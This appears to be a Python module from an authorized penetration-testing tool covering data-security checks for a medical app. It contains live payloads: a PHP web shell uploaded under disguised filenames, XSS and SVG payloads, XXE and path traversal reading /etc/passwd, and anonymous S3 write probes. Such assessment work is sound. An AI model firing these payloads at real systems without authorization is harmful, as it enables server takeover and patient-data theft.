"""
nspect - tasks/data.py
FDA Scope Section 3: Data Security & Storage (Tasks 3.1 – 3.6)
"""

import os
import re
from core.utils import (info, ok, warn, err, task_hdr, run, curl,
                        save, check_tool, ts)
from core.config import CFG, mark, task_dir, already_done


# ─── 3.1 File Upload Security ───────────────────────────────────────────────────
def task_3_1():
    if already_done("3.1"): ok("3.1 already done"); return
    task_hdr("3.1", "File Upload Security", "CRITICAL")
    d = task_dir("3.1")
    url = CFG.target_url
    findings = []

    # Create test payloads
    webshell = "<?php echo shell_exec($_GET['cmd']); ?>"
    save(webshell, f"{d}/test_shell.php")
    save("<script>alert(document.cookie)</script>", f"{d}/test_xss.html")
    save("PENTEST_MARKER", f"{d}/test.txt")

    # Upload test — PHP shell disguised as image
    for ep in ["/api/upload", "/upload", "/api/images/upload", "/api/profile/avatar"]:
        for filename, mimetype in [
            ("shell.php", "image/jpeg"),
            ("shell.php.jpg", "image/jpeg"),
            ("shell.phtml", "image/jpeg"),
            ("shell.php5", "image/jpeg"),
            ("shell.jpg.php", "image/jpeg"),
        ]:
            out, _ = curl(f"{url}{ep}", extra_args=[
                "-X", "POST",
                "-F", f"file=@{d}/test_shell.php;filename={filename};type={mimetype}",
            ], timeout=15, silent=True)
            if "success" in out.lower() or "uploaded" in out.lower() or "url" in out.lower():
                findings.append(f"File upload bypass: {filename} as {mimetype} at {ep}")
                save(out, f"{d}/upload_bypass_{filename}.txt")
                warn(f"UPLOAD BYPASS: {filename} uploaded at {ep}")

    # XXE via image metadata (EXIF injection)
    save("""# XXE via Image Upload (Advanced)
# Create malicious JPEG with XXE payload in EXIF:
# exiftool -DocumentName="<?xml version='1.0'?><!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><foo>&xxe;</foo>" image.jpg
# Upload via /api/upload — if server parses image metadata with XML parser → XXE
""", f"{d}/xxe_upload_guide.txt")

    # SVG upload for XSS
    svg_xss = """<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)">
<text>SVG XSS</text></svg>"""
    save(svg_xss, f"{d}/xss.svg")
    for ep in ["/api/upload", "/upload"]:
        out, _ = curl(f"{url}{ep}", extra_args=[
            "-X", "POST", "-F", f"file=@{d}/xss.svg;type=image/svg+xml"
        ], timeout=15, silent=True)
        if "success" in out.lower() or "url" in out.lower():
            findings.append(f"SVG file upload allowed at {ep} — XSS risk")

    save("""# File Upload Manual Testing Guide
# 1. Test allowed extensions: .php .php5 .phtml .asp .aspx .jsp .py
# 2. Content-Type bypass: send PHP with Content-Type: image/jpeg
# 3. Double extension: file.php.jpg — many parsers take last extension
# 4. Null byte: file.php%00.jpg — truncates at null byte on some servers
# 5. Magic bytes: prepend JPEG magic (FF D8 FF) before PHP code
# 6. Archive attack: upload .zip with traversal path (zip slip)
#    jar cvf evil.zip ../../webroot/shell.php
# 7. After upload: look for URL in response → access it → confirm execution
""", f"{d}/upload_guide.txt")

    status = "FAIL" if findings else "PARTIAL"
    mark("3.1", status, "; ".join(findings) if findings else "No upload bypass auto-detected",
         severity="CRITICAL" if findings else "HIGH",
         cvss=9.8 if findings else 0.0)
    ok("Task 3.1 complete")


# ─── 3.2 S3 Bucket Security ─────────────────────────────────────────────────────
def task_3_2():
    if already_done("3.2"): ok("3.2 already done"); return
    task_hdr("3.2", "S3 Bucket Security (PHI Storage)", "CRITICAL")
    d = task_dir("3.2")
    findings = []

    buckets = list(set(CFG.s3_buckets)) if CFG.s3_buckets else []

    # Guess bucket names if not discovered
    t = CFG.target_host.split(".")[0]
    guesses = [
        t, f"{t}-prod", f"{t}-staging", f"{t}-dev", f"{t}-uploads",
        f"{t}-images", f"{t}-patients", f"{t}-records", f"{t}-reports",
        f"{t}-backup", f"{t}-static", f"{t}-assets", f"{t}-data",
        f"{t}-medical", f"{t}-ehr", f"{t}-dicom",
    ]
    buckets = list(set(buckets + guesses))
    save("\n".join(buckets), f"{d}/bucket_candidates.txt")
    info(f"Testing {len(buckets)} bucket candidates…")

    for bucket in buckets:
        bucket_d = f"{d}/{bucket}"
        os.makedirs(bucket_d, exist_ok=True)

        # Check bucket existence
        out, _ = run(["aws", "s3api", "get-bucket-location",
                      "--bucket", bucket, "--no-sign-request"],
                     timeout=15, silent=True)
        if "LocationConstraint" not in out and "NoSuchBucket" in out:
            continue  # doesn't exist
        ok(f"Bucket found: {bucket}")

        # Block public access
        bpa, _ = run(["aws", "s3api", "get-public-access-block",
                       "--bucket", bucket, "--no-sign-request"],
                      outfile=f"{bucket_d}/public_access_block.json", timeout=15, silent=True)
        if "false" in bpa.lower():
            findings.append(f"S3 {bucket}: Block Public Access has FALSE settings → exposed!")
            warn(f"S3 PUBLIC ACCESS GAP: {bucket}")

        # Bucket policy
        pol, _ = run(["aws", "s3api", "get-bucket-policy",
                       "--bucket", bucket, "--no-sign-request"],
                      outfile=f"{bucket_d}/bucket_policy.json", timeout=15, silent=True)
        if '"Principal": "*"' in pol or '"Principal":"*"' in pol:
            findings.append(f"S3 {bucket}: Bucket policy allows all principals (*)")
            warn(f"S3 WILDCARD POLICY: {bucket}")

        # ACL
        acl, _ = run(["aws", "s3api", "get-bucket-acl",
                       "--bucket", bucket, "--no-sign-request"],
                      outfile=f"{bucket_d}/bucket_acl.json", timeout=15, silent=True)
        if "AllUsers" in acl or "AuthenticatedUsers" in acl:
            findings.append(f"S3 {bucket}: ACL exposes bucket to public/all-AWS-users")
            warn(f"S3 ACL EXPOSURE: {bucket}")

        # Try anonymous listing
        list_out, rc = run(["aws", "s3", "ls", f"s3://{bucket}", "--no-sign-request"],
                            outfile=f"{bucket_d}/anonymous_listing.txt", timeout=15, silent=True)
        if rc == 0 and list_out.strip():
            findings.append(f"S3 {bucket}: Anonymous listing allowed — {len(list_out.splitlines())} objects visible")
            warn(f"S3 PUBLIC LISTING: {bucket}")

        # Try anonymous write
        test_key = "nspect_pentest_marker.txt"
        write_out, write_rc = run(["aws", "s3", "cp",
                                    "-", f"s3://{bucket}/{test_key}",
                                    "--no-sign-request"],
                                   timeout=10, silent=True)
        if write_rc == 0:
            findings.append(f"S3 {bucket}: Anonymous WRITE allowed! (CRITICAL — cleaned up)")
            warn(f"S3 PUBLIC WRITE: {bucket}")
            # Clean up immediately
            run(["aws", "s3", "rm", f"s3://{bucket}/{test_key}", "--no-sign-request"],
                timeout=10, silent=True)

        # Encryption check
        enc, _ = run(["aws", "s3api", "get-bucket-encryption",
                       "--bucket", bucket, "--no-sign-request"],
                      outfile=f"{bucket_d}/encryption.json", timeout=15, silent=True)
        if "ServerSideEncryptionConfiguration" not in enc:
            findings.append(f"S3 {bucket}: Default encryption not configured")

        # Versioning
        ver, _ = run(["aws", "s3api", "get-bucket-versioning",
                       "--bucket", bucket, "--no-sign-request"],
                      outfile=f"{bucket_d}/versioning.json", timeout=15, silent=True)
        if "Enabled" not in ver:
            findings.append(f"S3 {bucket}: Versioning not enabled — deleted files unrecoverable")

    status = "FAIL" if findings else "PASS"
    mark("3.2", status, "; ".join(findings[:5]) if findings else "S3 buckets appear secure",
         severity="CRITICAL" if any("listing" in f.lower() or "write" in f.lower() for f in findings) else "HIGH",
         cvss=9.1 if findings else 0.0)
    ok("Task 3.2 complete")


# ─── 3.3 IDOR File Access ───────────────────────────────────────────────────────
def task_3_3():
    if already_done("3.3"): ok("3.3 already done"); return
    task_hdr("3.3", "IDOR – File / Document Access", "HIGH")
    d = task_dir("3.3")
    url = CFG.target_url
    findings = []

    # Enumerate file/document endpoints
    file_paths = [
        "/api/images/1", "/api/reports/1", "/api/records/1",
        "/api/documents/1", "/api/files/1", "/api/photos/1",
    ]
    for path in file_paths:
        for id_val in ["1", "2", "3", "../admin/config", "../../etc/passwd"]:
            test_url = path.replace("/1", f"/{id_val}")
            out, _ = curl(f"{url}{test_url}", timeout=10, silent=True)
            if id_val == "../../etc/passwd" and "root:" in out:
                findings.append(f"PATH TRAVERSAL: {test_url} → /etc/passwd exposed!")
                save(out, f"{d}/traversal_passwd.txt")
                warn(f"PATH TRAVERSAL FOUND: {test_url}")
            elif out and len(out) > 100 and "unauthorized" not in out.lower():
                findings.append(f"IDOR file: {test_url} ({id_val})")

    # Pre-signed URL expiry test
    save(f"""# Pre-signed URL IDOR Test (Burp Suite + AWS)
# 1. Authenticate and access a patient file (e.g. GET /api/report/42)
# 2. Response likely contains a pre-signed S3 URL:
#    https://{CFG.aws_bucket}.s3.amazonaws.com/reports/42.pdf?X-Amz-Signature=...
# 3. Change: /reports/42.pdf → /reports/43.pdf (another patient)
# 4. Does it return 200? → IDOR via S3 pre-signed URL
# 5. Test URL expiry: wait beyond X-Amz-Expires → should return 403
#    If still 200 → pre-signed URL not expiring correctly
""", f"{d}/presigned_url_guide.txt")

    status = "FAIL" if findings else "PARTIAL"
    mark("3.3", status, "; ".join(findings) if findings else "No file IDOR auto-detected",
         severity="HIGH", cvss=7.1)
    ok("Task 3.3 complete")


# ─── 3.4 Encryption at Rest / in Transit ────────────────────────────────────────
def task_3_4():
    if already_done("3.4"): ok("3.4 already done"); return
    task_hdr("3.4", "Encryption at Rest & in Transit", "CRITICAL")
    d = task_dir("3.4")
    findings = []

    # In-transit: reuse TLS results
    tls_file = os.path.join(CFG.out_dir, "task_1_3", "testssl.txt")
    if os.path.exists(tls_file):
        tls_content = open(tls_file).read()
        if "VULNERABLE" in tls_content or "TLSv1 offered" in tls_content:
            findings.append("Weak TLS configuration — see task 1.3 for details")

    # S3 encryption check (reuse from 3.2 output)
    for bucket in CFG.s3_buckets:
        enc_file = os.path.join(CFG.out_dir, "task_3_2", bucket, "encryption.json")
        if os.path.exists(enc_file):
            enc = open(enc_file).read()
            if "AES256" not in enc and "aws:kms" not in enc:
                findings.append(f"S3 {bucket}: No encryption at rest")

    # RDS encryption check
    aws_args = ["--region", CFG.aws_region]
    if CFG.aws_profile:
        aws_args += ["--profile", CFG.aws_profile]
    rds_out, _ = run(["aws", "rds", "describe-db-instances"] + aws_args +
                      ["--query", "DBInstances[*].{ID:DBInstanceIdentifier,Encrypted:StorageEncrypted}"],
                      outfile=f"{d}/rds_encryption.json", timeout=20, silent=True)
    if "false" in rds_out.lower():
        findings.append("RDS instance with StorageEncrypted: false")
        warn("RDS UNENCRYPTED!")

    # EBS volume encryption
    ec2_out, _ = run(["aws", "ec2", "describe-volumes"] + aws_args +
                      ["--query", "Volumes[*].{ID:VolumeId,Encrypted:Encrypted,State:State}"],
                      outfile=f"{d}/ebs_encryption.json", timeout=20, silent=True)
    if "false" in ec2_out.lower():
        findings.append("EBS volume(s) with Encrypted: false")
        warn("EBS UNENCRYPTED volumes found!")

    # HTTP → HTTPS redirect check
    http_out, _ = curl(f"http://{CFG.target_host}", extra_args=["-I", "--max-redirs", "0"],
                       timeout=15, silent=True)
    if "301" not in http_out and "302" not in http_out and "https" not in http_out.lower():
        findings.append("HTTP not redirecting to HTTPS — cleartext transmission possible")
        warn("NO HTTP→HTTPS REDIRECT!")

    status = "FAIL" if findings else "PASS"
    mark("3.4", status, "; ".join(findings) if findings else "Encryption appears correctly configured",
         severity="CRITICAL" if findings else "INFO",
         cvss=7.5 if findings else 0.0)
    ok("Task 3.4 complete")


# ─── 3.5 Sensitive Data Exposure ────────────────────────────────────────────────
def task_3_5():
    if already_done("3.5"): ok("3.5 already done"); return
    task_hdr("3.5", "Sensitive Data Exposure (PHI/PII)", "HIGH")
    d = task_dir("3.5")
    url = CFG.target_url
    findings = []

    # Scan API responses for PII patterns
    endpoints = ["/api/user", "/api/profile", "/api/patients", "/api/records"]
    pii_patterns = {
        "SSN": r'\b\d{3}-\d{2}-\d{4}\b',
        "DOB": r'\b\d{4}-\d{2}-\d{2}\b',
        "Phone": r'\b\d{3}[-.\s]\d{3}[-.\s]\d{4}\b',
        "Email": r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
        "Credit Card": r'\b(?:\d{4}[- ]?){3}\d{4}\b',
        "MRN": r'\bMRN[:\s]*\d{6,}\b',
    }

    headers = []
    if CFG.jwt:
        headers = ["-H", f"Authorization: Bearer {CFG.jwt}"]

    for ep in endpoints:
        out, _ = curl(f"{url}{ep}", extra_args=headers, timeout=15, silent=True)
        for label, pattern in pii_patterns.items():
            hits = re.findall(pattern, out)
            if hits:
                findings.append(f"PII in API response {ep}: {label} pattern found")
                warn(f"PII EXPOSED: {label} in {ep}")
                save(f"Pattern: {label}\nMatches (REDACTED for evidence): {len(hits)} found",
                     f"{d}/pii_{ep.replace('/','_')}_{label}.txt")

    # Check if passwords returned in API responses
    for ep in endpoints:
        out, _ = curl(f"{url}{ep}", extra_args=headers, timeout=15, silent=True)
        if re.search(r'"password"\s*:\s*"[^"]+"', out):
            findings.append(f"Password field exposed in API response: {ep}")
            warn(f"PASSWORD IN RESPONSE: {ep}")

    status = "FAIL" if findings else "PASS"
    mark("3.5", status, "; ".join(findings) if findings else "No sensitive data exposure detected",
         severity="HIGH" if findings else "INFO",
         cvss=7.5 if findings else 0.0)
    ok("Task 3.5 complete")


# ─── 3.6 Database Security ──────────────────────────────────────────────────────
def task_3_6():
    if already_done("3.6"): ok("3.6 already done"); return
    task_hdr("3.6", "Database Security Posture", "MEDIUM")
    d = task_dir("3.6")
    findings = []

    aws_args = ["--region", CFG.aws_region]
    if CFG.aws_profile:
        aws_args += ["--profile", CFG.aws_profile]

    # RDS public accessibility
    rds_out, _ = run(["aws", "rds", "describe-db-instances"] + aws_args +
                      ["--query", "DBInstances[*].{ID:DBInstanceIdentifier,Public:PubliclyAccessible,Multi:MultiAZ,Encrypt:StorageEncrypted,Engine:Engine,Version:EngineVersion}"],
                      outfile=f"{d}/rds_instances.json", timeout=20, silent=True)
    if "true" in rds_out.lower() and "publiclyaccessible" in rds_out.lower():
        findings.append("RDS instance publicly accessible from internet!")
        warn("RDS PUBLIC EXPOSURE!")

    # RDS snapshots public
    snap_out, _ = run(["aws", "rds", "describe-db-snapshots"] + aws_args,
                       outfile=f"{d}/rds_snapshots.json", timeout=20, silent=True)
    # Check for public snapshots
    pub_snap_out, _ = run(["aws", "rds", "describe-db-snapshots"] + aws_args +
                           ["--include-public", "--snapshot-type", "public"],
                           outfile=f"{d}/rds_public_snapshots.json", timeout=20, silent=True)
    if pub_snap_out.strip() and pub_snap_out.strip() != "{}":
        findings.append("Public RDS snapshots found — database restorable by anyone!")
        warn("PUBLIC RDS SNAPSHOTS!")

    # Direct DB port check (nmap)
    for port, svc in [(3306, "MySQL"), (5432, "PostgreSQL"), (1433, "MSSQL"), (27017, "MongoDB")]:
        out, _ = run(["nmap", "-p", str(port), "--open", "-oN",
                      f"{d}/db_port_{port}.txt", CFG.target_host], timeout=30, silent=True)
        if "open" in out:
            findings.append(f"Database port {port} ({svc}) open on target host!")
            warn(f"DB PORT OPEN: {port}/{svc}")

    status = "FAIL" if findings else "PASS"
    mark("3.6", status, "; ".join(findings) if findings else "Database appears properly secured",
         severity="CRITICAL" if any("public" in f.lower() for f in findings) else "MEDIUM",
         cvss=9.8 if any("public" in f.lower() for f in findings) else 5.0)
    ok("Task 3.6 complete")


# ─── Exports ────────────────────────────────────────────────────────────────────
DATA_TASKS = {
    "3.1": task_3_1,
    "3.2": task_3_2,
    "3.3": task_3_3,
    "3.4": task_3_4,
    "3.5": task_3_5,
    "3.6": task_3_6,
}
